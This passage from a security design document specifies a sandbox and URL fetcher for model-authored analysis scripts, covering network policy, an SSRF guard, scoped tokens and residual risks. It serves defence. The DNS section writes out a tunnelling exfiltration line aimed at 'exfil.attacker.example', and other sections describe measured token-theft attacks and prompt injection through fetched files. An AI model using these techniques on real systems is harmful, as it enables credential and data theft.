reachable**, including artefacts it merely relays from GCS, since the sandbox's token is not
scoped per route and a script can hand-roll HTTP whether or not a wrapper exists.

**Denied by omission, each load-bearing:** the internet (no `ipBlock` rule of any kind — no
`pip install`, no mining payload, nowhere to POST results); keycloak and its database;
rag-service and chat-backend (denying chat-backend also means a script cannot re-enter the chat
API with the caller's session); and **mcp-server**, which closes the obvious laundering route —
a script that could reach mcp-server would inherit its permission through
`allow-ingress-db-api` and its whole registered tool surface.

**169.254.169.254 is not something this policy is written to cover, and the policy is not what
makes it safe.** Link-local traffic is exactly the class already proven exempt from
NetworkPolicy on this dataplane in the *ingress* direction, so the egress direction had to be
measured rather than inferred — and it was, from inside the running sandbox pod on
daly-staging on 2026-08-31: the metadata root path and the token path (both with
`Metadata-Flavor: Google`), the link-local kubelet source `169.254.4.6` on 80 and 10250, and
the node addresses `10.0.0.9` on 80 and 10250 and `10.0.0.8` on 10250 all timed out at a 6 s
timeout. Read that as a fact about the substrate it was taken on — Cilium v1.18 under
`datapathProvider: ADVANCED_DATAPATH` — which is also what would invalidate it; re-measure
after a dataplane change instead of citing this paragraph. What is load-bearing is still the
node pool: `GKE_METADATA` mode plus no Workload Identity binding for the KSA (the sandbox KSA
carries no `iam.gke.io/gcp-service-account` annotation), so even a policy-engine gap yields no
usable GCP credential.

### On DNS: none, and `hostAliases` instead

An earlier draft allowed kube-dns and booked DNS tunnelling as a low-bandwidth residual "at a
few hundred bytes per query". That was wrong by three orders of magnitude. A pod with egress to
CoreDNS sustains on the order of 10³ queries/second at ~200 usable base32 bytes per query name
— **~200 KB/s, tens of megabytes inside the wall clock**. It needs no POST and no response:
`socket.getaddrinfo(b32(chunk) + ".exfil.attacker.example")` is the whole payload, and the
resolver walks it upstream to the attacker's authoritative server for free. A GCP access token
is about 1 KB, so five queries.

So: no kube-dns rule, and `hostAliases` pinning db-api and results-api to their ClusterIPs,
substituted by `deploy.sh` at deploy time. **All four name forms per IP** (bare, `.genetics`,
`.genetics.svc`, `.genetics.svc.cluster.local`), because the `files` NSS module does no
search-domain expansion. `/etc/nsswitch.conf` must list `files` before `dns` — absent the file,
glibc defaults to `dns [!UNAVAIL=return] files` and every lookup stalls the full resolver
timeout before it reaches `hostAliases`, which `readOnlyRootFilesystem` makes unfixable at
runtime. That is asserted twice, at build time and at supervisor startup.

The operational cost is the residual: a Service deleted and recreated out of band leaves the
sandbox pointing at a dead IP until it is re-rendered and rolled. **A stale IP cannot become a
wrong destination** — the policy selects pods, not IP blocks, and Dataplane V2 evaluates egress
post-DNAT, against the identity of the pod the connection actually lands on. Traffic to a
reused ClusterIP resolves to a workload the policy does not permit and is dropped. The
stale-IP failure mode is a connection error in every case, never a silent misdelivery.

### The URL fetcher: a second pod, because the fetch must not happen in the first one

The sandbox has no egress and keeps none. External files reach an analysis by being fetched
*outside* it and delivered in as bytes. The question that decides the design is not whether to
fetch, but **which pod holds the socket that dials an attacker-chosen address.**

chat-backend was the obvious candidate and is the wrong one. It holds `INTERNAL_API_SECRET`,
`GATEWAY_IDENTITY_SECRET`, `SANDBOX_TOKEN_SIGNING_KEY` and the model API keys, and it runs
under a service account bound by Workload Identity to a GSA with BigQuery and GCS roles. A
server-side request forgery there reads the metadata endpoint and walks out with all of it. So
the fetch happens in a **dedicated pod that holds none of those things**: its own service
account with no GCP binding, no mounted token, no secret, a read-only rootfs and no shell. The
route is the only thing in it, and there is nothing behind the route to steal.

**Two layers, and neither substitutes for the other.** The NetworkPolicy is the outer one and
is stated in the fetcher's own file, `k8s/network-policies/url-fetcher-policy.yaml`: ingress
from `app: chat-backend` only, egress 443 to `0.0.0.0/0` with RFC1918, `169.254.0.0/16` and
`100.64.0.0/10` excepted, plus the DNS this pod needs and the sandbox refuses. DNS is **two**
rules on 53/UDP+TCP, both pod selectors in `kube-system`: `k8s-app: kube-dns`, and
`k8s-app: node-local-dns` because NodeLocal DNSCache is enabled on the clusters. Under that
addon on Dataplane V2 the query is still addressed to the kube-dns ClusterIP but Cilium
redirects it to the node-local pod and judges it against *that* pod's identity, so the
kube-dns rule alone denies every lookup and each fetch fails to resolve rather than failing to
connect; the addon's link-local cache address is not a substitute, since node-local-dns runs
here with `-setupinterface=false` and answers on no such address.
`scripts/test-network-policies.py` holds the pair to exactly those two selectors and refuses
any ipBlock on 53. It is the namespace's second egress policy; `sandbox-policy.yaml`'s reasoning is unaffected, because
neither policy selects the other's pod. The in-process guard is the inner one, and it exists
because an `except`-block egress policy still permits every public address: a permitted host
that redirects to another permitted host which proxies inward is not visible at the network
layer at all.

#### What the guard refuses, and where the decision lives

`url-fetcher/guard.py` decides before a socket is opened. In order: the scheme (https, and
plain http only under the development allowance below); userinfo in the URL, which is a way to
steer a request at a host that reads it; the metadata endpoint **by name** as well as by
address; an address written as a literal, classified immediately so that `169.254.169.254` and
`10.0.0.1` are refused for what they are rather than for being absent from a list; the host
allow-list; the port; and finally the resolved addresses — **every** answer the resolver gave,
not only the one that will be dialled, so a mixed answer cannot have its private half picked
later. Loopback, link-local, multicast, RFC1918, CGNAT, reserved and the IPv4-mapped, 6to4 and
Teredo forms that carry one of those inside an IPv6 address are all refused.

The host policy is an **allow-list and it is configuration**, read from the deployment's
environment: widening it is a manifest change, not a code change. An entry is an exact host
name unless it is written with a leading dot, which admits that domain and every subdomain of
it (`Guard.host_allowed`); the address-class check still applies to whatever such a name
resolves to. A refusal **names the
policy** in its message, so a host somebody wants arrives as a visible request to widen the
list rather than as an invisible dead end — that visibility is the demand signal the
measurement behind this feature could not supply, because it sampled a system that visibly
could not fetch. The two policies are conjunctive: putting `127.0.0.1` in the allow-list does
not get it past the address check.

#### Connect to the address you validated

The guard returns an address, and the fetch **connects to that address** rather than handing
the hostname back to a client library that would resolve it again. A name that answers public
during the check and private during the connect — DNS rebinding — walks through an otherwise
correct guard untouched, and every mainstream HTTP client re-resolves inside its own connect
path. `url-fetcher/fetch.py` opens the socket at the validated address itself and passes the
hostname to TLS separately as `server_hostname`, so the certificate is still verified against
the name. **Redirects are followed by hand** and every hop re-runs the entire check, capped, for
the same reason: each hop is a new URL.

The remaining bounds: a byte cap that **aborts the stream at the cap** rather than truncating,
because a short file that looks like a whole one is the worse failure; a declared
`Content-Length` over the cap refused before the body is read at all; a wall-clock deadline
spanning every hop; and no transform of the bytes — `Accept-Encoding: identity` goes out, so
anything gzipped in the response is the file being gzipped, and an upstream error page is
reported as the content type and first bytes it actually was, never sniffed and repaired.

#### The two constructions, and why a manifest cannot produce the permissive one

The local proving ground serves its fixture over loopback, and the deployed fetcher must refuse
loopback. Both hold because they are **two constructions of one guard, not one guard with a
switch**. `allow_loopback_origin` is a constructor argument. `url-fetcher/main.py` is the
production entrypoint: it defines no command-line flags at all and reads three environment
variables of which none reaches that argument. At startup it raises — it does not `assert`,
because `PYTHONOPTIMIZE` is an environment variable a manifest can set and would delete the
check — unless the **address-class policy specifically** is what refuses `127.0.0.1`,
`169.254.169.254` and `10.0.0.1`. Each probe runs over `https` against a guard whose allow-list
*contains* the literal, so neither the scheme gate nor the host allow-list can answer first,
and the refusal is matched against the address policy's name rather than merely being a
refusal. A tripwire that asks only "was something refused" passes with the address-class check
deleted, which is the one edit it exists to catch. `url-fetcher/devserver.py` is the test
entrypoint; it differs by that one argument, binds loopback by default, and is not in the
image.

**Both halves of that are enforced at build time, not asserted.** `url-fetcher/.dockerignore`
keeps `devserver.py` out of the build context, and `url-fetcher/build-checks.py` — which runs
inside the builder stage, the way `sandbox/build-checks.py` does — fails the build if it finds
it there, if any shipped module passes `allow_loopback_origin` as anything but a literal
`False`, if `Guard`'s own default is flipped, if the final stage ships a module outside the
four production ones, or if the entrypoint is anything but exec-form `/usr/bin/python3
/app/main.py` with no `CMD`. It also runs `main.py`'s startup tripwire against the staged
sources, so a guard that stopped refusing the three literals fails the build rather than
CrashLoopBackOffing the pod.

**The CA bundle it verifies against is the builder stage's, not the distroless base's.** The
debian12 base's bundle predates roots that allow-listed hosts chain to, and a host on the
allow-list whose chain does not verify refuses every fetch while the pod stays healthy. The
final stage copies the builder's bundle over the base's at the path `SSL_CERT_FILE` names;
`build-checks.py` loads that staged file and handshakes each exactly-named host in
`guard.py`'s default allow-list against it. A verification failure fails the build. A host
the build machine cannot reach is printed as not judged and does not, and a suffix entry
names no single host to probe. The trust store therefore follows the builder image's
`ca-certificates`, which is the price of not hand-maintaining extra roots.

None of that is enforcement unless the builder stage is in the build, and a check inside that
stage cannot establish it: BuildKit builds only the stages the target depends on, so a final
stage that copies the four modules straight from the context prunes the builder and the build
exits 0 having run no assertion at all — measured twice. The dependency is the final stage's
`COPY --from=builder` lines, and what holds them there is out of the image:
`assert_fetcher_dockerfile_gated` in `scripts/lib/env.sh`, which both `scripts/build.sh` and
`scripts/build-all.sh` call before `docker build` and which refuses a final stage whose `COPY`
lines do not come from a stage that runs `build-checks.py`.

The last gap is the one no image can close — a manifest
`command:` overrides any `ENTRYPOINT` — so `scripts/deploy.sh` refuses to apply
`k8s/deployments/url-fetcher.yaml` when its container declares `command:` or `args:`.

The allowance unlocks a loopback origin and **nothing else**. That is what lets
`scripts/external-inputs-proving-ground.py` measure the four dangerous classes —
`169.254.169.254`, RFC1918, loopback, and a redirect from a permitted origin into either —
against the *permissive* instance, where no allowance can be masking them, and measure loopback
refusal against a second instance running `main.py`, the deployed configuration.

#### The HTTP contract between chat-backend and the fetcher

Stated in prose here for the same reason the supervisor's contract is: the two ends cannot
import one module, and this is the one enumeration in these docs that is not generated.

**`GET /healthz`** → `200 {"status": "ok", "allowed_hosts": [...]}`, where `allowed_hosts` is
the guard's host allow-list as configured in this deployment. It rides on this route because it
is the one chat-backend can already reach, and because chat-backend's system prompt names the
reachable hosts to the model: a list hand-copied into that prompt would rot the next time
`URL_FETCHER_ALLOWED_HOSTS` changed. The model learns the same policy from a
`refused_by_policy` message anyway, so nothing is disclosed here that a caller could not
already obtain — it only saves the wasted fetch.

**A missing field and an empty list are different answers, and the prompt says something
different for each.** No field at all is a fetcher that predates it, which
`url_fetch_client.UrlFetchClient.allowed_hosts` reads as *unknown*: the prompt then says
nothing about hosts, and the model finds out by being refused. An empty list is a fetcher
configured to reach nowhere, which is knowable, so the prompt tells the model that URL inputs
are unavailable in this deployment and to ask for an upload instead. Reading the empty list as
unknown would have thrown that away.

**`POST /fetch`**, the only other route. The request body is a JSON object carrying `url` and
**nothing else** — an unknown field is a 400 rather than being ignored, so nothing that could
steer the request can arrive unnoticed later. A success is `200` with `url` (the final URL
after redirects), `name` (a sanitised file name derived from that URL), `size_bytes`, `sha256`,
`content_type`, `content_encoding` (absent or `identity` — see `unrequested_encoding` below;
both are origin-supplied strings reduced to printable ASCII and truncated by `_header` in
`url-fetcher/fetch.py`, because they are reported as data and nothing downstream trusts them),
`redirects`, and `content_b64`. `size_bytes` is the whole file: a length-delimited body that
ends before its declared `Content-Length` is a failure, never a short 200, because CPython
answers a cut-short `read(amt)` with `b""` rather than `IncompleteRead` and a caller has no
field it could inspect to tell 5 bytes of a 400 KB table from the table.

A failure is a non-2xx carrying `{"error": {"type", "message", "retryable"}}`, with `type` one
of `refused_by_policy` (403), `invalid_request` (400 or 413), `too_large` (413), `timed_out`
(504), `truncated` (502, the short-body case above), `unrequested_encoding` (502 — the request
sends `Accept-Encoding: identity`, and a response that ignores it is refused rather than
relayed, because a compression ratio the service did not ask for carries past the byte cap;
a gzipped *file*, which declares no `Content-Encoding`, is unaffected), `unreachable` (502),
`internal_error` (500, a bug in this service: **not** retryable, and the exception class is the
whole disclosure) or `upstream_status` (502, and the only type that carries evidence:
`upstream_status`, `upstream_content_type` and `upstream_body_prefix_b64`). `retryable` is what
chat-backend sets its own retry decision from; `message` is what the model is told, which is
why the policy refusals name the policy — and why they do **not** name the address a host
resolved to, which would make the service a DNS-resolution oracle for every allow-listed host
and put an internal address into a chat transcript.

The envelope is universal: `HEAD`, `OPTIONS`, `TRACE` and any unknown verb are answered with it
too, rather than with the HTML error page `BaseHTTPRequestHandler` produces by default, and the
request line is not echoed back in the message. Any answer sent without the request body having
been read closes the connection and says `Connection: close`; chat-backend uses a keep-alive
pool, and a refusal that leaves an undrained body in the stream gets it parsed as the next
request line, which misaligns responses against requests.

**No authentication, by design**, on the same standing as the supervisor's `/execute`: the pod
holds no credential it could verify a caller against, and the NetworkPolicy's ingress
allow-list is the control. Putting a shared secret here would place a credential in the one pod
in the namespace that talks to the open internet, which is the trade this pod exists to avoid.

**The fetcher never learns who asked.** No identity is in the request, none is logged, the
default access log line — which begins with the client address — is suppressed, and
`handle_error` is overridden for the same reason: its default prints the client address and a
full traceback to stderr, which a caller disconnecting mid-write is enough to trigger. That is not
incidental: it is why the per-user fetch cache lives in chat-backend and not here.

**How long chat-backend gives the fetches.** `run_analysis` resolves every URL input before it
mints anything, so the fetches and the execution share one turn budget
(`ServerToolExecutor._RUN_ANALYSIS_DEADLINE_S`, 300 s). The split reserves the execution's
worst case first — connect + body write + the supervisor's queued wait + `timeout_s` + margin,
210 s at the default `timeout_s` of 60 and 270 s at the maximum 120 — and gives resolution
`min(url_count × the client's per-fetch worst case, whatever is left)` — at most 90 s at the
default and at most 30 s at the maximum, whichever term is smaller, so a single url at the
default gets 45 s. Which term cut a fetch off decides what the model is told: the reservation
answers `InputBudgetExceeded` and is not retryable, the fetcher's own worst case answers
`InputUnavailable` and is. Nothing is refused before it is tried. Charging every call the fetcher's
per-fetch worst case up front refused calls nothing had slowed — a single cached URL with a
high `timeout_s` was enough — where the reservation fires only against a fetch that actually
overruns it, as `InputBudgetExceeded` naming the reserve and the `timeout_s` that set it. The
run's own `timeout_s` is never shortened to pay for a fetch, because what remains after
resolution covers one worst-case attempt by construction of that bound. An attachment is a
local read and costs nothing against it.

---

## 4. Credentials

**The sandbox never holds `INTERNAL_API_SECRET`.** That secret authenticates the *service*, not
the *request*; it does not expire; and a script that reads it can reach db-api and results-api
directly and forever, from anywhere those services are reachable. It already leaked into
model-authored scripts once — that is what `_ALLOWED_ENV_KEYS` is scar tissue from.

A network policy is not a sufficient substitute either. mcp-server is permitted through
`allow-ingress-db-api` and is itself reachable from outside, so anything that could drive
mcp-server could reach BigQuery behind it. The sandbox must not become a second instance of
that shape: its network position and its credential must *both* be narrow.

**The credential.** chat-backend mints, per execution, **two** HS256 JWTs — one per audience,
so a token captured from a results-api request cannot be replayed at db-api — signed with a
dedicated `SANDBOX_TOKEN_SIGNING_KEY`, deliberately not `INTERNAL_API_SECRET`: separate key,
separate blast radius, independent rotation. Chosen over an opaque token plus introspection
because db-api is stateless and has no store, and introspection would require it to call
chat-backend, inverting the dependency direction.

| claim | value | purpose |
|---|---|---|
| `iss` | `"chat-backend"` | rejects tokens minted by anything else |
| `aud` | `"db-api"` or `"results-api"` | prevents cross-service replay |
| `sub` | authenticated user email | attribution to a person |
| `sid` | chat session id | makes `endpoint_access` lines attributable to a conversation |
| `jti` | the execution id | the join key across chat-backend, the sandbox and db-api |
| `iat`, `exp` | 5-minute lifetime | the wall clock is at most 120s; the slack covers a slow BigQuery job started at the last moment |
| `scope` | `"query:views"` | a hook for later per-view narrowing; **only its presence is checked** |

**Clock skew, and why the TTL only covers half of it.** The TTL absorbs skew in the *past*
direction. It does nothing forward: PyJWT ≥ 2.10 raises `ImmatureSignatureError` as soon as
`iat > now`, so a verifier whose clock runs a fraction of a second behind the minter's rejects a
freshly minted token outright. Both verifiers pass `leeway=5`, which applies to `exp`, `nbf` and
`iat` alike and does **not** loosen the 300s bound — the max-age check is separate code that
compares `iat` against `time.time()` directly and stays exact.

**How the tokens reach the script.** In the **body of the POST**, never in the pod spec, a
ConfigMap or a Secret — chat-backend cannot set environment variables on a running pod, and a
pod-spec value would turn a per-execution credential into a static pod-lifetime one. The
supervisor writes them to a mode-0600 file under `/scratch/<id>` and puts only its **path** in
the child's environment, because `/proc/<pid>/environ` is readable at the shared uid. The SDK
reads the file once and unlinks it.

**The file is not an exposure bound, and read-once-and-unlink closes nothing by itself.** A
detached `setsid()` grandchild of an *earlier* execution was measured reading this execution's
file inside that window, and a raw `/proc/self/mem` scan in the child recovered tokens from
executions that had already completed. The **memory** route is closed by the fork server. The
**same-uid resident** route is closed for a resident of an earlier execution (the subreaper
sweep) and open for one of the same execution. What the file is genuinely load-bearing for is
different: the child needs its credential and the fork server must not carry it, so a file the
supervisor writes and the child opens is a route from one to the other that does not pass
through the process in between.

**Validation must not inherit fail-open.** db-api's `require_auth` begins
`if not INTERNAL_API_SECRET … : return`, with a startup warning as the only signal. That is
deliberate for the shared-secret path and unacceptable for the sandbox path, which is the one
caller whose input is attacker-influenced. The rules:

1. A sandbox-shaped bearer is routed to the sandbox validator **before** the unset-secret early
   return can short-circuit it.
2. **Discriminate on the JOSE header, never by counting dots.** "Three dot-separated segments"
   matches every RS256 Google Identity Token as well; using it would 401 that entire class of
   caller. Base64url-decode the first segment unverified, read `alg`, and route to the sandbox
   validator only when it is `HS256`. The header selects a *validator*, never a key or an
   algorithm to trust.
3. Every claim in the table is required and validated. A failure is a hard `401` — never a
   fallthrough to another auth path.
4. The response caps are **defaults for every request**, relaxed for a verified non-sandbox
   principal, rather than sandbox-audience penalties. Otherwise presenting a *weaker*
   credential buys *looser* limits, which is the wrong gradient.
5. results-api enforces a response-**byte** cap and no row cap. The row counter recognised only
   JSON while TSV is the default format of every bulk range endpoint, and parsing the buffered
   body to count was itself a memory amplifier. Its byte cap is likewise a default for all
   requests, relaxed for the shared secret, a Google id_token or a per-user API token, because
   auth-gateway sends real users straight there with no shared secret.
6. **db-api and results-api refuse to start** when `SANDBOX_ENABLED` is true and either secret
   is unset. The trigger is the sandbox being deployed, not the signing key being present — with
   the trigger on the key, a deployment carrying *neither* secret never fires the check, boots
   fail-open, and the sandbox reaches it by sending no `Authorization` header at all.
7. `SANDBOX_TOKEN_SIGNING_KEY` is in `deploy.sh`'s secret-existence gate, so the pair cannot be
   deployed apart in the first place.

---

## 5. MCP exposure

**People must not be able to execute code via MCP calls.** Three layers enforce it, and each is
independently required: the design assumes any one can be defeated by a future refactor, a
config change or a mistake, and requires that the other two still hold.

**Layer 1 — registration.** `run_analysis` and `read_artifact` are in mcp-server's *hardcoded*
disabled set, not the env-driven half. `run_analysis` additionally has no `@_tool()` handler
at all, which matters because a disabled set can only subtract. Every handler in
`register_mcp_tools` registers through one gate, `_gate(mcp, disabled_tools, code_execution)`,
so "a disabled set can only subtract" is now a property of that gate rather than of scattered
per-site guards. A tool is registered on `/mcp` from the moment its definition exists unless
it is excluded, so each exclusion landed in the same change that defined the tool.
`list_capabilities` is deliberately *not* excluded: an exclusion set padded with names that
are not security controls stops reading as a security control.

**Layer 2 — NetworkPolicy.** The sandbox's ingress rule admits chat-backend only; mcp-server is
denied at the network layer. Read it as a **hop-level** control, not a capability-level one: the
namespace admits mcp-server to chat-backend, mcp-server holds both `INTERNAL_API_SECRET` and
`CHAT_BACKEND_URL`, and chat-backend is the one pod the sandbox admits — so
`mcp-server → chat-backend → sandbox` is open at the network level by construction. That
transitive path is held shut by layer 1 and by the identity check, not by this policy. The
collapse to one `code_execution` boolean leaves this layer alone: it names pods, and no choice of
tool surface can make the sandbox admit one it does not already admit.

**Layer 3 — tests.** `tests/test_mcp_server.py` asserts the two names are absent from the
**actual `/mcp` tool list**, enumerated from the live `FastMCP` instance rather than from the
constant: asserting on the constant tests that someone typed the name, asserting on the tool
list tests that the registration path honoured it. Two further assertions: registering with an
**empty** disabled set still does not produce `run_analysis` (the property configuration cannot
undo), and the name is present in the constant (the property an operator greps for). The
route-level assertion ships as an **import-graph** assertion — importing `mcp_server` in a
subprocess must leave `sandbox_client` out of `sys.modules` — which is the stronger form while
`chat_api` is a separate app that is never mounted, and must be rewritten as route enumeration
if that ever changes. `register_proxy_tools` is an accepted residual: a tool an external MCP
server contributes under the name `run_analysis` routes to that server and cannot reach our
sandbox client.

**Why layer 1 alone is insufficient.** The disabled set is assembled at runtime from mutable
inputs and there is a second registration path filtered by a different set, so a name omitted
from a list is one refactor away from being re-registered. mcp-server's reachability is broad —
not behind oauth2-proxy, four bearer paths, one of whose audiences anyone with a Google account
can mint against. And the precedent is already in this repo: mcp-server sits on both sides of
`allow-ingress-db-api`, so anything that could drive it could reach BigQuery behind it. With
all three layers, the worst case from a registration mistake is a tool that appears in the list
and fails every invocation with a connection error — noisy, visible, and not code execution.

---

## 6. Abuse cases and the control that stops each

| abuse | control |
|---|---|
| Crypto mining / CPU burn | the CPU limit, the wall clock, and no egress to a pool or a payload |
| Exfiltration via db-api | the per-request caps (defaults, not penalties), `endpoint_access` attribution by `sub`/`sid`/`jti`, and no network path off the cluster |
| Exfiltration via DNS | eliminated: no kube-dns egress, `hostAliases` only |
| Resource exhaustion starving chat-backend | separate pod, separate node pool, its own cgroup limits; the queue is bounded in depth *and* wait |
| Reading another user's data on disk | retained artifacts are sealed under a per-execution key; the live window is not closed |
| Serving another user attacker-controlled bytes | the manifest's digests, re-checked on the way out |
| Persisting across executions | `/scratch/<id>` is per-execution and wiped; unrecognised entries are wiped at startup; the runtime-supplied `/tmp` and `/dev/shm` — which the pod spec neither declares nor can remove — are wiped before every fork; the fork server sweeps what reparents to it |
| Executing code via MCP | section 5's three layers |
| Dialling an internal address from a model-chosen URL | the socket is in a pod that holds nothing (section 3, "The URL fetcher"): no GCP identity, no token, no secret. The egress policy (`k8s/network-policies/url-fetcher-policy.yaml`) excepts RFC1918, link-local and CGNAT, and `url-fetcher/guard.py` re-classifies the resolved addresses at **every** redirect hop, which is the half the network layer cannot see |

### `read_artifact`: lifecycle, authorization, and what the retention window serves

The tool takes an artifact **name**, never a path and never a model-supplied execution id.
chat-backend resolves it server-side against executions owned by the requesting **user and**
chat session — the `(sub, sid)` pair, since `sid` arrives in the request body and authorizes
nothing on its own — and `404`s otherwise. Name collisions within one `(sub, sid)` key resolve
to the most recently completed still-retained execution that produced the name. It then proxies
over HTTP to the sandbox and performs **no local filesystem access at all**: the descriptor
checks run inside the sandbox pod, against the directory the hostile child actually wrote to.
`SUBAGENT_ALLOWED_PATHS` never gains a reader.

**The `execution_id` is the authorisation on the HTTP surface, and the qualifier is
load-bearing.** It is a uuid4 minted per execution, equal to the tokens' `jti`, never rendered
to the model, and there is no route that lists execution ids — so combined with the ingress
policy it has exactly the standing `/execute` has. **It is not a filesystem property.**
`/scratch` is fully enumerable by any process at the shared uid; measured from inside a second
execution's child, which listed it, found a previous execution's directory and read its
`artifacts/private.csv`. The id bounds who can ask *the supervisor* for bytes; it bounds nothing
about who can open the file.

**What the window serves: the bytes the manifest described, or nothing.** The same measurement
showed the peer artifact could be overwritten and a new file planted beside it, so for the
retention window this route would have handed attacker-controlled content back under another
user's execution id with every descriptor check satisfied. `build_manifest` therefore hashes
every file it lists and keeps the map **in the supervisor's memory** — never on the filesystem,
since a manifest written to `/scratch` would be forged in the same breath as the file it
describes. On the way out: a name **not in the manifest** is `404`, refused before it is
opened; a name whose **bytes have changed** is `409 ArtifactModified`, a distinct answer on
purpose, because a caller holding a legitimate id and a manifest that named the file is
entitled to know the answer is "this is no longer what you were told about" rather than a `404`
it would read as an expired window; a file larger than the read cap is listed with no digest,
so a later truncation makes it unverifiable rather than servable.

**Artifact encryption at rest.** Between the reap and the manifest the supervisor seals the
retained artifacts in place with AES-256-GCM under a per-execution key that exists only in its
memory and is never written anywhere; the read opens them again on the way out. The associated
data binds the execution id **and** the name, so a sealed file moved between names or lifted
into another execution fails authentication.

**The property is "a retained directory is sealed or empty", and it is structural.** Stated
over the directory rather than over every artifact because the second sentence was measurably
false: the seal pass runs on the completion path, so any exception out of `_execute_inner`
propagated past it and the directory was retained for the whole window with the child's
plaintext where it wrote it — the original demonstrated attack, reproduced against the sealed
build. It is now enforced on the retain path itself, which every route to retention passes
through.

**What it does and does not close.** It closes the cross-execution read of a **completed**
execution. It does **not** close the live window: the child writes plaintext with a raw
`open()` into its own artifacts directory and there is no SDK chokepoint to intercept, so a
same-uid resident reading *during* an execution is untouched. Nor does it make the key
unreachable — the key inherits exactly what the digest map has, YAMA `ptrace_scope=1` plus the
supervisor being the child's **ancestor**, and **not** seccomp: `RuntimeDefault` allows
`ptrace`, measured. Under runsc, uid 0 could write `ptrace_scope=0`, so "no uid 0 in the
sandbox" is load-bearing here rather than hygiene.

**Deletion is not covered by any of this.** A same-uid process can still delete a retained
artifact, and the answer is then an honest `404`.

### The audit trail, and what it is worth

The SDK writes one record per call on a dedicated fd; the supervisor holds the read end and
re-parses, re-frames and re-stamps every record from the **tokens'** `sub`/`sid`/`jti` before
putting it on the pod's stdout. Every cap — per-record bytes, per-execution bytes, rate — is
applied there, by the process the child cannot reach into, and none is keyed on anything the
child writes. In-SDK controls were defeated by running them: records were forged with a logger
call and with `os.write` to the fd number the script reads from its own environment, and
silenced with `logger.disabled`, the level, a filter and handler removal.

So attribution and framing are trustworthy: a child cannot name another user, cannot break the
bracket framing, and cannot put text outside the admitted record shapes on an operator's
stream. **The records are still not an account of what a script did.** A script can emit
well-formed records for calls it never made, `client._executor.<method>()` reads data with no
record at all, and a child can lose its own records by flooding its pipe (bounded and counted)
or by suppressing them inside its own process, where nothing on the read end can see it happen
— the summary a suppressing script produces is byte-identical to one that made no calls. **A
zero-record summary means "this supervisor read no records".** Under an assumption of
compromise, db-api's and results-api's own `endpoint_access` lines, written outside this pod,
are what hold.

---

## 7. Residual risk

Stated plainly. This design contains code execution; it does not make it safe in the abstract.

1. **gVisor escape.** gVisor reduces the kernel attack surface; it does not remove it, and it
   has had its own CVEs. An escape reaches the sandbox node — which is why that node runs a
   dedicated, minimally-privileged service account rather than the suite's. What an escape
   yields is node-local logging/monitoring/registry-pull identity plus whatever the node's
   network position allows, not BigQuery and GCS. It is still an escape.
2. **Stale `hostAliases` after an out-of-band Service recreation.** Loud (connection errors),
   never a silent misdelivery — see section 3.
3. **An authorized user can still extract data manually.** They could before, through the
   browser and the existing tools. The sandbox is not sold as preventing this.
4. **Wrong answers.** Nothing here makes a model-authored analysis scientifically correct. An
   injected or merely confused script can produce a plausible, wrong result inside every
   control listed above. This is the risk the sandbox does not address at all, and it is
   arguably the most likely one to occur.
5. **db-api's shared-secret path is still fail-open, and this design widens its exposure.** An
   unset `INTERNAL_API_SECRET` still makes `require_auth` return early for any request that is
   not a sandbox-shaped bearer. Today that is reachable only by chat-backend and mcp-server,
   both of which run code the suite authored; this design adds a caller that runs
   *attacker-authored* code and gives it a network path, and the fail-open is reachable from it
   by sending **no `Authorization` header at all**. Rules 4 and 6 in section 4 narrow it. What
   genuinely remains: a deployment with the sandbox **not** deployed and the secret unset is
   still fail-open for chat-backend and mcp-server traffic — pre-existing, not fixed here — and
   rule 6 is a *startup* check, so it constrains configuration rather than runtime.
6. **No PodDisruptionBudget for the sandbox.** Node auto-upgrade or repair kills an in-flight
   script; the model sees an error and retries. A *blocking* budget would be actively harmful:
   the pool is pinned at one node, so an unsatisfiable budget would stall every upgrade and
   repair of it.
7. **The intra-execution window.** Everything the fork server and the subreaper sweep bound is
   *between* executions. A process forked by execution A is alive for the whole of A by
   construction, and reparents only when A's child exits; anything it does to A's own directory
   it does before the sweep runs. And the sweep itself is **unverified under gVisor**, which
   implements `prctl` and `/proc` in the sentry; a subreaper that does not take degrades to the
   old behaviour and says so in the log.
8. **Duration is bounded, count is not.** The three read deadlines bound how long one
   connection can hold a handler thread; nothing caps concurrent connections or threads. The
   binding constraint is the pod task budget: roughly 16 silent connections per second, sending
   zero bytes, pins the pod at `pod_pids_limit`, after which `fork()` fails and `/execute`
   cannot run. Note the gradient — sending *zero* bytes is governed by the long idle bound and
   is therefore ~6.5x cheaper per connection than sending one. And the response **write** is
   unbounded: a client that sends a well-formed request and never reads the answer parks a
   handler in `write` for as long as it likes. The drain deadline bounds what that costs at
   shutdown; nothing bounds it during normal service.
9. **Timing and cost side channels.** A script can infer the existence of rows it cannot read
   by timing queries or observing `maximum_bytes_billed` failures. Not mitigated; the caller is
   an authorized user of those datasets anyway.
10. **A fetched file puts a remote party's text into the model's context.** Every control in
    section 3 bounds *where the bytes come from and what dials for them*; none of them bounds
    what the bytes say. Whoever controls a file the model was asked to fetch can write
    instructions into it, and the analysis that reads it may act on them. The tool description
    tells the model to treat fetched content as untrusted third-party data and never to follow
    instructions inside it (`tools/definitions.py` in genetics-mcp-server) — that is
    mitigation, not removal, and it is the only one there is. Everything downstream of the
    fetch is already built for hostile input: the script runs in the sandbox, its tokens are
    the user's own, and it can reach nothing the user could not. What is new is that the
    *prompt* now has a remote author.

---

## Verification: which harness proves what

| harness | proves | needs |
|---|---|---|
| `scripts/test-supervisor.py` | the wire contract, the queue, every supervisor limit watched *firing*, the artifact manifest and its integrity binding, encryption at rest, the fork server and its failure paths, cross-execution memory isolation, the bounded header read, the head deadlines, descriptor ownership, the shutdown gate, PID 1 orphan reaping | nothing: no cluster, no credentials, no image |
| `scripts/test-supervisor.py --container URL` | the same wire checks against the real image, plus the read-only rootfs, the pruned venv, the seeded font cache, the absence of credentials in the child's environment, and the gene-set bundle as an execution sees it (present, root-owned and unwritable, loaded by `genetics.enrichment` within the address-space cap) | a container from `scripts/run-sandbox-local.sh` |
